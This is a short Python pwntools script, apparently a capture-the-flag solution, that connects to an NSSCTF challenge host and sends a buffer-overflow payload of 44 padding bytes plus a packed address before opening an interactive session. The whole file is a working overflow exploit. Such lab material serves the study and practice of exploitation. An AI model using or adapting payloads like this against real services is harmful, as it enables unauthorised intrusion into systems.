#!/usr/bin/env python3
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = remote("node7.anna.nssctf.cn",24709)
def debug(x=''):
    gdb.attach(p,x)
    pause()
#ret_addr = 0x400561             
payload = b'A'*44 + p64(0x41348000)
p.sendline(payload)
p.interactive()
